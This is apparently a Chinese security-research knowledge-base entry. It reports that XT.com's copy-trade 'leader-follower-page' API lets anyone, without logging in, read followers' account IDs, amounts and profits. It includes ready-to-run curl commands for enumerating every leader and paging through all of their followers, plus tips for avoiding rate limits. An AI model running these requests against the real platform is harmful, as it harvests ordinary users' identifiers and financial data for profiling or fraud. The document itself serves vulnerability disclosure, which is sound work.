# XT.com 跟单 leader-follower-page 匿名可读：任意带单员的跟随者 accountId 与跟单资金/收益枚举

## 结论 / 原理
交易所跟单（copy-trade）公开面位于 `/fapi/trade/v1/public/copy-trade/**`（`/fapi/user/v1/public/copy-trade/**` 为等价别名）。
该命名空间下 `leader-follower-page` 直接把 `leaderAccountId` 当对象键查询，服务端既不校验调用者身份，
也不校验「该账户的 follower 是否只应本人/带单员可见」，因此匿名 GET 即可拿到任意带单员的跟随者名单。
返回的是**普通用户**侧数据（区别于公开的带单员经营数据）：
`accountId`、脱敏昵称 `followerName`、跟单本金 `followAmountTotal`、保证金 `followMarginU`、
收益 `followProfitU`、收益率 `followProfitRate`、跟随天数 `followDays`、记录 `id`。

`page` / `pageSize` 无上限（实测单带单员 `total=32`，page1/page2 各 10 条且 accountId 不重复），
因此可按 `page` 遍历单一带单员的全部 follower。

**横向扩量链**：`elite-leader-list-v2`（同样匿名）批量给出全平台带单员 `accountId` →
逐个替换 `leaderAccountId` → 累积平台用户 accountId 与资金规模画像。

## 前置条件
- 不需要任何账号 / token / Cookie / 设备签名，纯匿名 GET。
- 需要一个带单员 accountId；可从 `GET /fapi/trade/v1/public/copy-trade/elite-leader-list-v2` 的 `items[].accountId` 取得。
- 请求头 `device: web`、`lang: en`（否则可能回落 HTML/壳页而非 JSON）。
- 本机若有系统代理必须 `--noproxy '*'`：本环境平台代理对非目标主机统一回 502，不绕过会得到全阴性假结论。
- 只读 GET，建议串行 ≥2s，避免风控。

## 请求（可直接复现）
```bash
UA='Mozilla/5.0 ...'
# 1) 匿名取带单员名录（对象 ID 来源）
curl -s --noproxy '*' -A "$UA" \
  -H 'Accept: application/json' -H 'device: web' -H 'lang: en' \
  'https://www.xt.com/fapi/trade/v1/public/copy-trade/elite-leader-list-v2'

# 2) 读取指定带单员的 follower 列表
curl -s --noproxy '*' -A "$UA" \
  -H 'Accept: application/json' -H 'device: web' -H 'lang: en' \
  'https://www.xt.com/fapi/trade/v1/public/copy-trade/leader-follower-page?leaderAccountId=<LEADER_ACCOUNT_ID>&page=1&pageSize=10'

# 3) 翻页（page 递增到 ceil(total/ps)），再换 leaderAccountId 横向扩量
curl -s --noproxy '*' -A "$UA" \
  -H 'Accept: application/json' \
  'https://www.xt.com/fapi/trade/v1/public/copy-trade/leader-follower-page?leaderAccountId=<LEADER_ACCOUNT_ID>&page=2&pageSize=10'
```
别名前缀（同一后端，二选一）：
```bash
/fapi/user/v1/public/copy-trade/leader-follower-page?leaderAccountId=...&page=1&pageSize=10
```

## 返回结构（脱敏示意）
```
HTTP/2 200
access-control-allow-origin: *
api-path: /v1/public/copy-trade/leader-follower-page

{"returnCode":0,"msgInfo":"success",
 "result":{"page":1,"ps":10,"total":32,
   "items":[{"id":"3125358",
             "accountId":10260009453440,
             "followerName":"XTUSER-O1052ig9",
             "followAmountTotal":"<AMOUNT>",
             "followMarginU":"<AMOUNT>",
             "followProfitU":"<AMOUNT>",
             "followProfitRate":"<RATE>",
             "followDays":<N>}, ...]}}
```

## 判据
- 成立：HTTP 200 + `returnCode:0` + `result.total > 0` + `items[]` 中 `accountId` 非空，
  且 `followAmountTotal` / `followMarginU` / `followProfitU` 为真实业务数值；
- 翻页有效：`page` 递增后 `accountId` 与上一页不重复（证明可全量枚举而非固定首页）；
- 响应头 `access-control-allow-origin: *`（跨域同样放行，任意站点页面都能读）。

## 阴性对照（证明是对象级/字段级暴露，而非整站无鉴权）
```
GET /fapi/trade/v1/public/copy-trade/leader-stats?accountId=<普通用户accountId>
→ {"returnCode":..,"error":"invalid_leader","msgInfo":"invalid_leader"}   # 非带单员的 ID 被业务校验拒
GET /fapi/user/v1/user/collection/list
→ {"code":401,"msg":"Token expire"}                                        # 私有接口鉴权正常
```
结论：暴露点是「leader-follower 列表对匿名开放」，不是「任意 accountId 可直读账户」，
报告时按对象级访问控制验证 / 非预期业务数据暴露定性，不要夸大成全站未授权。

## 失败时的常见原因
| 现象 | 原因 |
|---|---|
| 200 但返回 HTML / 前端壳页 | 缺 `device: web` / `Accept: application/json` |
| 502 / 连接失败 / 超时 | 走了本地代理，需 `--noproxy '*'` |
| `total=0` 或 `items` 为空 | `leaderAccountId` 不是带单员（须用精英榜返回的 accountId） |
| 404 | 前缀写错，试 `/fapi/user/v1/public/copy-trade/...` 别名 |
| 429 / 间歇失败 | 触发风控，放慢到 3–5s、降并发 |

## 影响与定性
- 泄露内容：平台**普通用户**的 accountId（可用于跨接口关联/撞库前置）、跟单本金、保证金、收益、收益率、跟随天数。
- 结合精英榜可批量枚举，形成「带单员 → 其全部跟随者 → 资金规模」的平台用户图谱，可支撑定向社工/精准营销/竞品情报。
- 暂无写操作，故定 medium。
- **定性注意**：路径位于 `/public/` 命名空间且昵称已脱敏（`XTUSER-xxxx`），若产品设计上确实公开展示跟随者名单，
  则最低要求是裁剪 `accountId` 与所有金额字段；否则即为典型的对象级访问控制验证缺失 / 非预期业务数据暴露。
  写报告时把这两点同时写明，避免被反驳为「公开接口本就该公开」。

## 相关条目（同类模式、不同产品）
- `aeget-futures-user-copy-trade-leader-unauth-data-leak`（kb id 6179）：同为 `/v1/public/copy-trade/**` 白名单过宽，
  但暴露的是**带单员侧**经营数据（收益/回撤/胜率）；本条暴露 **follower 侧** accountId 与资金。两者互为横向扩量素材。